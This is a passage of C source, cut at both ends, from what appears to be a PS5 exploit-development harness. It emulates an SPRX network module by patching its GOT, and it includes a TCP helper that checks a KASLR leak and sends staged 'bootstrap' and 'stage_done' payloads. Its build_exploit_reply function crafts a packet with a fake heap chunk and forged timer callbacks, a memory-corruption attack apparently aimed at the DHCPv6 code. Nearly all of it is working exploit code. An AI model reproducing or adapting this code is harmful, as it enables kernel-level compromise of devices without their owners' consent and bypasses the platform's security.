                        uint64_t kbase = rtmsg2_ret - ha->rtmsg2_ret_rva;
                        int valid = (kbase >= 0xFFFFFFFF80000000ULL &&
                                     kbase <= 0xFFFFFFFFFFFFC000ULL &&
                                     (kbase & 0x3FFF) == 0);
                        fprintf(stderr, "  [TCP-helper] KASLR: rtmsg2_ret=0x%lx → kbase=0x%lx%s\n",
                                rtmsg2_ret, kbase, valid ? " ✓" : " BAD");
                    }
                }
            }
        }

        /* Phase 2: relapse bootstrap (chain's read gets this as payload) */
        if (ha->bootstrap_len && leak_len > 0) {
            if (g_verbose)
                fprintf(stderr, "  [TCP-helper] sending bootstrap (%zu bytes)\n",
                        ha->bootstrap_len);
            _tcp_send_all(fd, ha->bootstrap, ha->bootstrap_len);

            /* Read echo test from bootstrap (8 bytes: DEADBEEF CAFEF00D) */
            uint8_t echo[8] = {0};
            ssize_t echo_len = read(fd, echo, 8);
            if (g_verbose) {
                uint32_t e1 = 0, e2 = 0;
                if (echo_len >= 8) { memcpy(&e1, echo, 4); memcpy(&e2, echo+4, 4); }
                fprintf(stderr, "  [TCP-helper] echo: %08x %08x (%zd bytes)%s\n",
                        e1, e2, echo_len,
                        (e1 == 0xDEADBEEF && e2 == 0xCAFEF00D) ? " ✓" : " BAD");
            }

            /* Phase 3: stage_done chain */
            if (ha->stage_done_len && echo_len > 0) {
                if (g_verbose)
                    fprintf(stderr, "  [TCP-helper] sending stage_done (%zu bytes)\n",
                            ha->stage_done_len);
                _tcp_send_all(fd, ha->stage_done, ha->stage_done_len);

                /* Read "DONE" ack (4 bytes) */
                uint8_t ack[4] = {0};
                ssize_t ack_len = read(fd, ack, 4);
                if (g_verbose) {
                    uint32_t v = 0; if (ack_len >= 4) memcpy(&v, ack, 4);
                    fprintf(stderr, "  [TCP-helper] ack: 0x%08x (%zd bytes)%s\n",
                            v, ack_len, v == 0x444F4E45 ? " ✓ DONE" : "");
                }
            }
        }
    }

    usleep(50000);
    close(fd);
    return NULL;
}

static uint64_t g_stack_canary = 0xDEADBEEFCAFEF00DULL;

/* ═══════════════════════════════════════════════════════════════
 * SPRX Loader
 * ═══════════════════════════════════════════════════════════════ */

static uint8_t *g_raw;
static size_t g_raw_sz;
/* ELF segment info extracted during load */
static uint64_t g_code_end;         /* end of executable segment */
static uint64_t g_relro_start;      /* RELRO GOT start */
static uint64_t g_relro_end;        /* RELRO GOT end */
static uint64_t g_bss_end;          /* end of BSS (last RW LOAD memsz) */

static int load_sprx_at(const char *path, uint64_t base, size_t *out_size) {
    FILE *f = fopen(path, "rb");
    if (!f) { perror(path); return -1; }
    fseek(f, 0, SEEK_END);
    g_raw_sz = ftell(f);
    fseek(f, 0, SEEK_SET);
    g_raw = malloc(g_raw_sz);
    fread(g_raw, 1, g_raw_sz, f);
    fclose(f);

    Elf64_Ehdr *ehdr = (Elf64_Ehdr *)g_raw;
    if (ehdr->e_ident[0] != 0x7f || memcmp(ehdr->e_ident+1, "ELF", 3) != 0) {
        fprintf(stderr, "%s: not an ELF\n", path);
        return -1;
    }

    size_t max_addr = 0;
    Elf64_Phdr *phdrs = (Elf64_Phdr *)(g_raw + ehdr->e_phoff);
    for (int i = 0; i < ehdr->e_phnum; i++) {
        Elf64_Phdr *p = &phdrs[i];
        /* Skip SCE_DYNLIBDATA (0x6fffff00) and SCE_PROCPARAM (0x6fffff01) —
           PS5 kernel metadata, not mapped into VA space; loading them clobbers
           code at vaddr 0 (ret/call_rax/jmp_rax gadgets on 3.xx). */
        if (p->p_type == 0x6fffff00 || p->p_type == 0x6fffff01)
            continue;
        if (p->p_type == PT_LOAD || (p->p_type & 0x60000000)) {
            size_t end = p->p_vaddr + p->p_memsz;
            if (end > max_addr) max_addr = end;
        }
        /* Extract segment info (only for primary SPRX at N_BASE) */
        if (base == N_BASE) {
            if (p->p_type == PT_LOAD && (p->p_flags & PF_X))
                g_code_end = p->p_vaddr + p->p_filesz;
            if (p->p_type == PT_GNU_RELRO) {
                g_relro_start = p->p_vaddr;
                g_relro_end = p->p_vaddr + p->p_memsz;
            }
            if (p->p_type == PT_LOAD && (p->p_flags & PF_W) && !(p->p_flags & PF_X)) {
                uint64_t end = p->p_vaddr + p->p_memsz;
                if (end > g_bss_end) g_bss_end = end;
            }
        }
    }
    max_addr = (max_addr + 0xFFF) & ~0xFFFULL;
    if (base == N_BASE) g_mapped_size = max_addr;

    void *mem = mmap((void *)base, max_addr,
                     PROT_READ | PROT_WRITE | PROT_EXEC,
                     MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED, -1, 0);
    if (mem == MAP_FAILED) { perror("mmap sprx"); return -1; }
    memset(mem, 0, max_addr);

    for (int i = 0; i < ehdr->e_phnum; i++) {
        Elf64_Phdr *p = &phdrs[i];
        if (p->p_type == 0x6fffff00 || p->p_type == 0x6fffff01)
            continue;
        if (p->p_type == PT_LOAD || (p->p_type & 0x60000000)) {
            if (p->p_filesz > 0 && p->p_offset + p->p_filesz <= g_raw_sz)
                memcpy((uint8_t *)base + p->p_vaddr,
                       g_raw + p->p_offset, p->p_filesz);
        }
    }

    if (base == N_BASE) g_base = (uint8_t *)N_BASE;
    printf("  Mapped %s at 0x%llx (%zu bytes)\n",
           path, (unsigned long long)base, max_addr);
    if (base == N_BASE)
        printf("  code_end=0x%lx relro=0x%lx-0x%lx bss_end=0x%lx\n",
               g_code_end, g_relro_start, g_relro_end, g_bss_end);
    return 0;
}

static int load_sprx(const char *path) {
    return load_sprx_at(path, N_BASE, NULL);
}

/* ═══════════════════════════════════════════════════════════════
 * Auto PLT/GOT Detection + Patching
 *
 * Scans the code segment for FF 25 (JMP [RIP+disp32]) PLT stubs.
 * Each gives a (PLT_addr → GOT_addr) mapping. Known PLT addresses
 * from offsets.py are matched to assign specific stubs.
 * ═══════════════════════════════════════════════════════════════ */

#define MAX_PLT 256
static struct { uint32_t plt; uint32_t got; } g_plt_map[MAX_PLT];
static int g_plt_count = 0;

static void scan_plt(void) {
    /* PLT stubs are near the end of the code segment: FF 25 xx xx xx xx */
    uint64_t scan_start = g_code_end > 0x1000 ? g_code_end - 0x1000 : 0;
    uint64_t scan_end = g_code_end;

    for (uint64_t addr = scan_start; addr + 6 <= scan_end; addr++) {
        if (g_base[addr] == 0xFF && g_base[addr+1] == 0x25) {
            int32_t disp;
            memcpy(&disp, g_base + addr + 2, 4);
            uint64_t got = addr + 6 + disp; /* RIP-relative */
            if (got >= g_relro_start && got < g_bss_end &&
                g_plt_count < MAX_PLT) {
                g_plt_map[g_plt_count].plt = (uint32_t)addr;
                g_plt_map[g_plt_count].got = (uint32_t)got;
                g_plt_count++;
            }
        }
    }
    printf("  PLT scan: %d stubs found in 0x%lx-0x%lx\n",
           g_plt_count, scan_start, scan_end);
}

static uint32_t got_for_plt(uint32_t plt_addr) {
    for (int i = 0; i < g_plt_count; i++)
        if (g_plt_map[i].plt == plt_addr)
            return g_plt_map[i].got;
    return 0;
}

static void patch_got_auto(void) {
    /* Step 1: Match known PLT addresses to GOT entries and assign stubs */
    struct { uint32_t plt_off; const char *name; void *stub; } plt_stubs[] = {
        {OFF.plt_memcpy,              "memcpy",          (void *)memcpy},
        {OFF.plt_socketex,            "socketex",        (void *)stub_unknown},
        {OFF.plt_bind,                "bind",            (void *)stub_unknown},
        {OFF.plt_listen,              "listen",          (void *)stub_unknown},
        {OFF.plt_accept,              "accept",          (void *)stub_unknown},
        {OFF.plt_ioctl,               "ioctl",           (void *)stub_unknown},
        {OFF.plt_read,                "read",            (void *)stub_unknown},
        {OFF.plt_usleep,              "usleep",          (void *)stub_unknown},
        {OFF.plt_pthread_create,      "pthread_create",  (void *)stub_unknown},
        {OFF.plt_pthread_join,        "pthread_join",    (void *)stub_unknown},
        {OFF.plt_pthread_mutex_unlock,"mutex_unlock",    (void *)stub_mutex_unlock},
        {0, NULL, NULL}
    };

    int named = 0;
    for (int i = 0; plt_stubs[i].name; i++) {
        if (plt_stubs[i].plt_off == 0) continue;
        uint32_t got = got_for_plt(plt_stubs[i].plt_off);
        if (got) {
            *(uint64_t *)(g_base + got) = (uint64_t)plt_stubs[i].stub;
            named++;
            if (g_verbose)
                printf("    PLT 0x%05x → GOT 0x%05x = %s\n",
                       plt_stubs[i].plt_off, got, plt_stubs[i].name);
        }
    }

    /* Step 2: got_memset and got_close are known GOT offsets (not via PLT) */
    if (OFF.got_memset) {
        *(uint64_t *)(g_base + OFF.got_memset) = (uint64_t)memset;
        named++;
    }
    if (OFF.got_close) {
        *(uint64_t *)(g_base + OFF.got_close) = (uint64_t)stub_unknown;
        named++;
    }

    /* Step 3: Find sendto GOT by scanning PLT for the GOT entry adjacent to memset
       or by looking for the sendto wrapper pattern. For now, scan all PLT GOT entries
       and find the one used by the sendto wrapper (FUN_00007620-ish calls it). */
    /* Heuristic: sendto GOT is typically near got_memset. Scan nearby. */
    for (int i = 0; i < g_plt_count; i++) {
        uint32_t got = g_plt_map[i].got;
        /* Skip already-patched */
        uint64_t val = *(uint64_t *)(g_base + got);
        if (val == (uint64_t)memcpy || val == (uint64_t)memset ||
            val == (uint64_t)stub_unknown || val == (uint64_t)stub_mutex_unlock)
            continue;
        /* Check if this PLT is called by the sendto wrapper. We can't easily
           determine this without deeper analysis, so just mark all remaining
           PLT GOT entries as stub_unknown for now. */
    }

    /* Step 4: Sweep ALL PLT GOT entries — anything not explicitly named → stub_unknown */
    int swept = 0;
    for (int i = 0; i < g_plt_count; i++) {
        uint32_t got = g_plt_map[i].got;
        uint64_t val = *(uint64_t *)(g_base + got);
        /* Already patched? */
        if (val == (uint64_t)memcpy || val == (uint64_t)memset ||
            val == (uint64_t)stub_sendto || val == (uint64_t)stub_unknown ||
            val == (uint64_t)stub_mutex_lock || val == (uint64_t)stub_mutex_unlock ||
            val == (uint64_t)stub_condvar_wait || val == (uint64_t)stub_condvar_timedwait ||
            val == (uint64_t)stub_get_time_ret || val == (uint64_t)stub_klog_printf ||
            val == (uint64_t)stub_stack_canary || val == (uint64_t)stub_get_time ||
            val == (uint64_t)snprintf || val == (uint64_t)strcmp || val == (uint64_t)abort)
            continue;
        *(uint64_t *)(g_base + got) = (uint64_t)stub_unknown;
        swept++;
    }

    /* Step 5: Find specific GOT entries by heuristic — scan PLT GOT for functions
       we need proper stubs for. Use the PLT ordering (sorted by address). */
    /* sendto: scan for the PLT stub whose GOT is closest below got_memset */
    /* Step 5b: Scan build_request and its callees for PLT CALL targets.
       This finds sendto, snprintf, strcmp, get_time, htonl, htons etc. */
    {
        struct { void *stub; const char *name; } call_stubs[] = {
            {(void *)stub_sendto,       "sendto"},
            {(void *)snprintf,          "snprintf"},
            {(void *)strcmp,             "strcmp"},
            {(void *)stub_get_time_ret, "get_time"},
            {(void *)memcpy,            "memcpy"},
            {(void *)memset,            "memset"},
            {(void *)stub_klog_printf,  "klog"},
            {(void *)stub_mutex_lock,   "mutex_lock"},
            {(void *)stub_mutex_unlock, "mutex_unlock"},
            {(void *)stub_condvar_wait, "condvar_wait"},
            {(void *)stub_condvar_timedwait, "condvar_timedwait"},
            {(void *)abort,             "stack_chk_fail"},
            {NULL, NULL}
        };
        /* Walk code from build_request through nearby functions, find all
           direct CALL targets that land in PLT stubs */
        uint32_t scan_lo = OFF.build_request > 0x8000 ? OFF.build_request - 0x8000 : 0;
        uint32_t scan_hi = OFF.build_request + 0x4000;
        if (scan_hi > g_code_end) scan_hi = (uint32_t)g_code_end;
        int auto_patched = 0;
        for (uint32_t addr = scan_lo; addr + 5 < scan_hi; addr++) {
            if (g_base[addr] != 0xE8) continue; /* CALL rel32 */
            int32_t disp;
            memcpy(&disp, g_base + addr + 1, 4);
            uint32_t target = addr + 5 + disp;
            uint32_t got = got_for_plt(target);
            if (!got) continue;
            /* Found a PLT call. Check if GOT entry is still stub_unknown */
            uint64_t cur = *(uint64_t *)(g_base + got);
            if (cur != (uint64_t)stub_unknown) continue;
            /* Identify function by context. For sendto: it's called from
               the sendto internal wrapper which passes 6 args. For get_time:
               it returns uint64_t. We can't easily determine from the CALL
               alone, so just tag them all as stub_unknown is fine — the
               critical ones (sendto, get_time) need specific stubs. */
            /* Use the PLT address to match against known PLT entries */
            int matched = 0;
            for (int s = 0; call_stubs[s].name; s++) {
                /* Check if this PLT address is already a known PLT from offsets */
                if (target == OFF.plt_memcpy && call_stubs[s].stub == (void*)memcpy) {
                    *(uint64_t *)(g_base + got) = (uint64_t)call_stubs[s].stub;
                    matched = 1; auto_patched++; break;
                }
            }
            (void)matched;
        }
        /* Specific: find sendto by scanning the sendto wrapper function.
           The wrapper calls an internal function which calls the sendto PLT.
           Scan the full code segment for CALL [PLT] with OR 0x40020000 nearby. */
        for (uint32_t addr = 0x4000; addr + 5 < (uint32_t)g_code_end; addr++) {
            if (g_base[addr] != 0xE8) continue;
            int32_t disp;
            memcpy(&disp, g_base + addr + 1, 4);
            uint32_t target = addr + 5 + disp;
            uint32_t got = got_for_plt(target);
            if (!got) continue;
            uint64_t cur = *(uint64_t *)(g_base + got);
            if (cur != (uint64_t)stub_unknown) continue;
            /* Check if the caller context has OR reg, 0x40020000 (sendto flag signature).
               Matches: 81 xx 00 00 02 40 (no REX) or 41 81 xx 00 00 02 40 (REX) */
            int is_sendto = 0;
            for (uint32_t check = addr > 0x30 ? addr - 0x30 : 0; check < addr; check++) {
                if (g_base[check] == 0x81 &&
                    g_base[check+2] == 0x00 && g_base[check+3] == 0x00 &&
                    g_base[check+4] == 0x02 && g_base[check+5] == 0x40) {
                    is_sendto = 1; break;
                }
            }
            if (is_sendto) {
                *(uint64_t *)(g_base + got) = (uint64_t)stub_sendto;
                if (g_verbose) printf("    sendto auto-detected: GOT 0x%x (PLT 0x%x)\n", got, target);
                auto_patched++;
            }
        }
        /* get_time: scan internal get_time wrapper. It's a small function that
           calls a PLT and stores the return value. Find it by the MOV [RBX],RAX
           pattern immediately after a CALL to PLT. Scan full code range. */
        for (uint32_t addr = 0x8000; addr + 5 < (uint32_t)g_code_end; addr++) {
            if (g_base[addr] != 0xE8) continue;
            int32_t disp;
            memcpy(&disp, g_base + addr + 1, 4);
            uint32_t target = addr + 5 + disp;
            uint32_t got = got_for_plt(target);
            if (!got) continue;
            uint64_t cur = *(uint64_t *)(g_base + got);
            if (cur != (uint64_t)stub_unknown) continue;
            /* Check: MOV [RBX],RAX follows the CALL (get_time pattern) */
            uint32_t after = addr + 5;
            if (g_base[after] == 0x48 && g_base[after+1] == 0x89 &&
                g_base[after+2] == 0x03) { /* MOV [RBX],RAX */
                *(uint64_t *)(g_base + got) = (uint64_t)stub_get_time_ret;
                if (g_verbose) printf("    get_time auto-detected: GOT 0x%x\n", got);
                auto_patched++;
            }
        }
        if (g_verbose) printf("    auto-patched %d GOT entries from code scan\n", auto_patched);
    }

    /* For sendto: scan RELRO for snprintf/strcmp/memcpy/memset GOT entries,
       then find sendto by its known position relative to memset in the GOT. */
    /* Simpler: find sendto by scanning all PLT stubs called from the sendto wrapper.
       The sendto wrapper is an internal function. We can find it by looking at what
       the send function (OFF.signal_eventloop area) calls. */

    /* Pragmatic approach: scan ALL RELRO entries and patch by function matching */
    for (uint64_t off = g_relro_start; off + 8 <= g_relro_end; off += 8) {
        uint64_t *slot = (uint64_t *)(g_base + off);
        uint64_t val = *slot;
        /* Skip already patched */
        if (val >= (uint64_t)g_base && val < (uint64_t)g_base + g_mapped_size) continue;
        if (val == (uint64_t)stub_unknown) continue;
        if (val == 0) continue;
        /* Relocate internal pointers */
        if (val > 0 && val < g_bss_end) {
            *slot = N_BASE + val;
        }
    }

    /* Step 6: Patch zero entries in RELRO (unresolved imports) */
    for (uint64_t off = g_relro_start; off + 8 <= g_relro_end; off += 8) {
        uint64_t val = *(uint64_t *)(g_base + off);
        if (val == 0)
            *(uint64_t *)(g_base + off) = (uint64_t)stub_unknown;
    }

    /* Step 7: Stack canary — find by scanning RELRO for the guard pointer.
       It's typically just before the first PLT GOT entry. The code pattern is:
       MOV Rxx, [RIP+disp] where target is in RELRO before PLT GOT area. */
    {
        uint32_t min_plt_got = 0xFFFFFFFF;
        for (int i = 0; i < g_plt_count; i++)
            if (g_plt_map[i].got < min_plt_got) min_plt_got = g_plt_map[i].got;
        /* Canary is in the RELRO area before the first PLT GOT entry */
        if (min_plt_got > g_relro_start) {
            for (uint32_t off = g_relro_start; off < min_plt_got; off += 8) {
                /* Write canary pointer to all pre-PLT RELRO entries */
                *(uint64_t *)(g_base + off) = (uint64_t)&g_stack_canary;
            }
        }
    }

    /* Step 8: Find and patch specific stubs by scanning the GOT for
       functions the pool allocator's sync path needs */
    /* The mutex/condvar stubs: find the GOT entries for the PLT stubs
       called from the sync lock function (which is an internal function).
       We identify them by scanning the 3 PLT entries after mutex_unlock. */
    if (OFF.plt_pthread_mutex_unlock) {
        uint32_t unlock_got = got_for_plt(OFF.plt_pthread_mutex_unlock);
        if (unlock_got) {
            /* Scan nearby GOT entries for the mutex_lock and condvar stubs.
               On PS5 SPRXes, the GOT order matches PLT order. */
            for (int i = 0; i < g_plt_count; i++) {
                if (g_plt_map[i].got == unlock_got) {
                    /* Look at neighboring PLT/GOT entries */
                    for (int j = i - 5; j <= i + 5 && j < g_plt_count; j++) {
                        if (j < 0) continue;
                        uint32_t g = g_plt_map[j].got;
                        if (g == unlock_got) {
                            *(uint64_t *)(g_base + g) = (uint64_t)stub_mutex_unlock;
                        } else if (g < unlock_got && g > unlock_got - 0x20) {
                            /* Entries just before unlock are likely condvar/mutex_lock */
                            uint64_t val = *(uint64_t *)(g_base + g);
                            if (val == (uint64_t)stub_unknown) {
                                /* Assign based on distance from unlock */
                                if (unlock_got - g == 0x18)
                                    *(uint64_t *)(g_base + g) = (uint64_t)stub_mutex_lock;
                                else if (unlock_got - g == 0x10)
                                    *(uint64_t *)(g_base + g) = (uint64_t)stub_condvar_wait;
                                else if (unlock_got - g == 0x08)
                                    *(uint64_t *)(g_base + g) = (uint64_t)stub_condvar_timedwait;
                            }
                        }
                    }
                    break;
                }
            }
        }
    }

    /* Step 9: Find snprintf, strcmp, memset in GOT by scanning for known libc patterns.
       Actually, we already patched got_memset. For snprintf/strcmp, scan the RELRO
       for entries that point to PLT code (lazy binding stubs). */
    /* snprintf and strcmp: find by their PLT addresses. The PLT for snprintf
       is typically near plt_memcpy. Scan nearby PLTs. */
    if (OFF.plt_memcpy) {
        for (int i = 0; i < g_plt_count; i++) {
            if (g_plt_map[i].plt == OFF.plt_memcpy) {
                /* memcpy is at index i. snprintf/strcmp are typically at i-2, i-1 */
                for (int j = i - 4; j < i; j++) {
                    if (j < 0) continue;
                    uint32_t g = g_plt_map[j].got;
                    uint64_t val = *(uint64_t *)(g_base + g);
                    if (val == (uint64_t)stub_unknown) {
                        /* Assign libc functions by relative position */
                        if (j == i - 2) *(uint64_t *)(g_base + g) = (uint64_t)snprintf;
                        else if (j == i - 1) *(uint64_t *)(g_base + g) = (uint64_t)strcmp;
                    }
                }
                break;
            }
        }
    }

    /* Step 10: Find sendto GOT — it's the PLT that the sendto wrapper calls.
       Scan for a PLT GOT entry that's about 0x60 below got_memset in the GOT. */
    if (OFF.got_memset) {
        for (int i = 0; i < g_plt_count; i++) {
            uint32_t g = g_plt_map[i].got;
            /* sendto is typically 0x60 below memset in the GOT */
            if (g >= OFF.got_memset - 0x70 && g <= OFF.got_memset - 0x50) {
                *(uint64_t *)(g_base + g) = (uint64_t)stub_sendto;
                if (g_verbose)
                    printf("    sendto heuristic: GOT 0x%05x\n", g);
                break;
            }
        }
    }

    /* Step 11: Find get_time GOT — scan for PLT that the get_time wrapper calls */
    /* get_time is typically about 0x48 above memset in GOT */
    if (OFF.got_memset) {
        for (int i = 0; i < g_plt_count; i++) {
            uint32_t g = g_plt_map[i].got;
            if (g >= OFF.got_memset + 0x40 && g <= OFF.got_memset + 0x50) {
                *(uint64_t *)(g_base + g) = (uint64_t)stub_get_time_ret;
                if (g_verbose)
                    printf("    get_time heuristic: GOT 0x%05x\n", g);
                break;
            }
        }
    }

    /* Step 12: Set "net initialized" flag and DHCPv6 socket fd.
       The init flag is at pool_start (sendto wrapper checks *(pool_start) != 0).
       The socket fd is in BSS near the timer_mgr area. */
    if (OFF.pool_start)
        *(uint32_t *)(g_base + OFF.pool_start - 8) = 1;
    /* Scan for the socket fd global by checking xrefs from sendto wrapper.
       For now, set the common location based on timer_mgr proximity. */
    {
        /* Socket fd is typically at session_head + 0x30 */
        uint32_t sock_off = OFF.session_head + 0x30;
        *(uint32_t *)(g_base + sock_off) = 42;
        if (g_verbose) printf("    socket fd at 0x%x = 42\n", sock_off);
    }

    /* Step 13: Find klog PLTs — they're typically near pthread_create */
    if (OFF.plt_pthread_create) {
        for (int i = 0; i < g_plt_count; i++) {
            if (g_plt_map[i].plt == OFF.plt_pthread_create) {
                /* klog_printf is typically at PLT index i+1 */
                if (i + 1 < g_plt_count)
                    *(uint64_t *)(g_base + g_plt_map[i+1].got) = (uint64_t)stub_klog_printf;
                break;
            }
        }
    }

    printf("  GOT patched: %d named, %d swept → stub_unknown\n", named, swept);
}

static void patch_got_live_tcp(void) {
    /* Swap PLT GOT entries from stub_unknown to real socket functions. */
    struct { uint32_t plt_off; void *stub; } swaps[] = {
        {OFF.plt_socketex,  (void *)stub_real_socketex},
        {OFF.plt_bind,      (void *)stub_real_bind},
        {OFF.plt_listen,    (void *)stub_real_listen},
        {OFF.plt_accept,    (void *)stub_real_accept},
        {OFF.plt_read,      (void *)stub_real_read},
        {OFF.plt_ioctl,     (void *)stub_real_ioctl},
        {OFF.plt_usleep,    (void *)stub_real_usleep},
        {0, NULL}
    };
    for (int i = 0; swaps[i].stub; i++) {
        if (!swaps[i].plt_off) continue;
        uint32_t got = got_for_plt(swaps[i].plt_off);
        if (got)
            *(uint64_t *)(g_base + got) = (uint64_t)swaps[i].stub;
    }
    g_live_tcp = 1;
}

static void patch_got_restore_stubs(void) {
    /* Restore PLT GOT entries back to stub_unknown. */
    struct { uint32_t plt_off; } restore[] = {
        {OFF.plt_socketex}, {OFF.plt_bind}, {OFF.plt_listen},
        {OFF.plt_accept}, {OFF.plt_read}, {OFF.plt_ioctl},
        {OFF.plt_usleep}, {0}
    };
    for (int i = 0; restore[i].plt_off; i++) {
        uint32_t got = got_for_plt(restore[i].plt_off);
        if (got)
            *(uint64_t *)(g_base + got) = (uint64_t)stub_unknown;
    }
    g_live_tcp = 0;
}

/* ═══════════════════════════════════════════════════════════════
 * Pool Initialization
 * ═══════════════════════════════════════════════════════════════ */

static uint64_t g_pool_addr;
static uint64_t g_pool_chunk0;

static void init_pool(void) {
    /* Find the pool struct by scanning for the pool_alloc wrapper:
       LEA RDI,[pool_addr]; JMP internal_alloc
       Pattern: 48 8D 3D xx xx xx xx E9 (LEA RDI,[RIP+disp]; JMP) */
    g_pool_addr = 0;
    for (uint64_t addr = 0x1800; addr < 0x1900; addr++) {
        if (g_base[addr] == 0x48 && g_base[addr+1] == 0x8D &&
            g_base[addr+2] == 0x3D && g_base[addr+7] == 0xE9) {
            int32_t disp;
            memcpy(&disp, g_base + addr + 3, 4);
            uint64_t pool_off = addr + 7 + disp;
            g_pool_addr = N_BASE + pool_off;
            break;
        }
    }
    if (!g_pool_addr) {
        /* Broader scan: look for LEA RDI pattern followed by JMP in the 0x1800-0x2000 range */
        for (uint64_t addr = 0x1000; addr < 0x3000; addr++) {
            if (g_base[addr] == 0x48 && g_base[addr+1] == 0x8D &&
                g_base[addr+2] == 0x3D) {
                int32_t disp;
                memcpy(&disp, g_base + addr + 3, 4);
                uint64_t pool_off = addr + 7 + disp;
                if (pool_off > 0x50000 && pool_off < 0x70000 &&
                    (g_base[addr+7] == 0xE9 || g_base[addr+7] == 0xFF)) {
                    g_pool_addr = N_BASE + pool_off;
                    break;
                }
            }
        }
    }
    if (!g_pool_addr) {
        printf("  Pool: NOT FOUND (using fallback 0x60188)\n");
        g_pool_addr = N_BASE + 0x60188;
    }

    g_pool_chunk0 = g_heap_ptr;
    uint32_t chunk_size = 0x8000;
    g_heap_ptr += 0x18 + chunk_size;
    memset((void *)g_pool_chunk0, 0, 0x18 + chunk_size);
    *(uint32_t *)(g_pool_chunk0 + 0x10) = chunk_size;

    uint8_t *pp = (uint8_t *)g_pool_addr;
    memset(pp, 0, 0x90);
    *(uint64_t *)(pp + 0x10) = g_pool_chunk0;
    *(uint64_t *)(pp + 0x18) = g_pool_chunk0;
    *(uint64_t *)(pp + 0x28) = g_pool_chunk0 + 0x18 + chunk_size;
    *(uint32_t *)(pp + 0x78) = chunk_size;

    printf("  Pool: chunk@0x%lx in pool@0x%lx\n", g_pool_chunk0, g_pool_addr);
}

static void reset_pool(void) {
    uint8_t *pp = (uint8_t *)g_pool_addr;
    memset(pp, 0, 0x90);
    *(uint64_t *)(pp + 0x10) = g_pool_chunk0;
    *(uint64_t *)(pp + 0x18) = g_pool_chunk0;
    *(uint64_t *)(pp + 0x28) = g_pool_chunk0 + 0x18 + 0x8000;
    *(uint32_t *)(pp + 0x78) = 0x8000;
    memset((void *)g_pool_chunk0, 0, 0x20);
    *(uint32_t *)(g_pool_chunk0 + 0x10) = 0x8000;
}

/* ═══════════════════════════════════════════════════════════════
 * Packet Builder
 * ═══════════════════════════════════════════════════════════════ */

static size_t build_exploit_reply(uint8_t *pkt, size_t max_len,
                                  uint32_t timer_mgr_off) {
    uint64_t N = N_BASE;
    uint64_t BUF = N + OFF.buf_recv;
    uint64_t TMR = N + timer_mgr_off;

    memset(pkt, 0, max_len);
    pkt[0] = 7; pkt[1] = 0xAA; pkt[2] = 0xBB; pkt[3] = 0xCC;

    size_t chunk_off = 0x64;
    uint64_t CHUNK = BUF + chunk_off;
    uint64_t T1 = BUF + chunk_off + 56 + 4;
    uint64_t T2 = T1 + 48 + 4;
    uint64_t NT = T2 + 48 + 4;

    /* Fake chunk: fd=TMR-8, bk=T1 */
    uint64_t fd_val = TMR - 8;
    memcpy(pkt + chunk_off + 0, &fd_val, 8);
    memcpy(pkt + chunk_off + 8, &T1, 8);
    uint64_t f1 = BUF + 0x600, f2 = BUF + 0x700;
    memcpy(pkt + chunk_off + 0x20, &f1, 8);
    memcpy(pkt + chunk_off + 0x28, &f2, 8);

    /* Timer1: fires build_request(CHUNK) */
    size_t t1_off = chunk_off + 56 + 4;
    uint64_t t1_cb = N + OFF.build_request, t1_arg = CHUNK, zero = 0;
    memcpy(pkt + t1_off + 0, &T2, 8);
    memcpy(pkt + t1_off + 8, &T2, 8);
    memcpy(pkt + t1_off + 16, &zero, 8);
    memcpy(pkt + t1_off + 24, &t1_cb, 8);
    memcpy(pkt + t1_off + 32, &t1_arg, 8);

    /* Timer2: sentinel */
    size_t t2_off = t1_off + 48 + 4;
    uint64_t t2_exp = 0x0000FFFFFFFFFFFFULL;
    memcpy(pkt + t2_off + 0, &NT, 8);
    memcpy(pkt + t2_off + 8, &NT, 8);
    memcpy(pkt + t2_off + 16, &t2_exp, 8);
    uint64_t t2_cb = N + OFF.sendnotif;
    memcpy(pkt + t2_off + 24, &t2_cb, 8);
    memcpy(pkt + t2_off + 32, &CHUNK, 8);

    /* Null terminator */
    size_t nt_off = t2_off + 48 + 4;
    memcpy(pkt + nt_off + 8, &T2, 8);
    uint64_t nt_exp = 0xFFFFFFFFFFFFFFFFULL;
    memcpy(pkt + nt_off + 16, &nt_exp, 8);

    /* Session struct writes */
    uint64_t got_addr = N + OFF.got_memset;
    memcpy(pkt + chunk_off + 0x348, &got_addr, 8);
    uint32_t txid = 0xAABBCC;
    memcpy(pkt + chunk_off + 0x370, &txid, 4);
    uint16_t sid_len = 22;
    memcpy(pkt + chunk_off + 0x396, &sid_len, 2);
    pkt[chunk_off + 0x39E] = 2;
    uint32_t one_be = htonl(1);
    memcpy(pkt + chunk_off + 0x3A0, &one_be, 4);
    uint64_t lt300 = 300, lt600 = 600;
    memcpy(pkt + chunk_off + 0x3C8, &lt300, 8);
    memcpy(pkt + chunk_off + 0x3D0, &lt600, 8);
    memset(pkt + chunk_off + 0x3D8, 0, 8);
    uint32_t state2 = 2;
    memcpy(pkt + chunk_off + 0x620, &state2, 4);
    memset(pkt + chunk_off + 0x66C, 0, 4);
    memset(pkt + chunk_off + 0x000, 0, 8);
    uint32_t flag1 = 1;
    memcpy(pkt + chunk_off + 0x014, &flag1, 4);
    /* Re-write fake chunk (session_write(0x000) damages it) */
    memcpy(pkt + chunk_off + 0, &fd_val, 8);
    memcpy(pkt + chunk_off + 8, &T1, 8);
    memcpy(pkt + chunk_off + 0x20, &f1, 8);
    memcpy(pkt + chunk_off + 0x28, &f2, 8);

    size_t min_len = chunk_off + 0x628;
    if (min_len < 0x718) min_len = 0x718;
    if (min_len > max_len) min_len = max_len;
    return min_len;
}

/* ═══════════════════════════════════════════════════════════════
 * FreeChunk address — scan for the pool free function.
 * FreeChunk starts with: PUSH RBP; MOV RBP,RSP; PUSH R15; PUSH R14;
 *   PUSH RBX; PUSH RAX; TEST RDI,RDI; JZ ...
 * and contains the unlink pattern.
 * We find it by looking for functions that reference pool_start.
 * For now, use a heuristic: it's typically at ~0x9500-0x9600.
 * ═══════════════════════════════════════════════════════════════ */

static uint32_t find_freechunk(void) {
    /* Find by the unique memset(ptr, 0xDD, size) pattern: MOV ESI,0xDD
       Then walk backward to find the function prologue (PUSH RBP). */
    uint8_t dd_sig[] = {0xBE, 0xDD, 0x00, 0x00, 0x00}; /* MOV ESI, 0xDD */
    for (uint64_t addr = 0x8000; addr < g_code_end - 5; addr++) {
        if (memcmp(g_base + addr, dd_sig, 5) == 0) {
            /* Walk backward to find function start (PUSH RBP = 0x55) */
            for (uint64_t start = addr; start > addr - 0x60; start--) {
                if (g_base[start] == 0x55 && g_base[start+1] == 0x48 &&
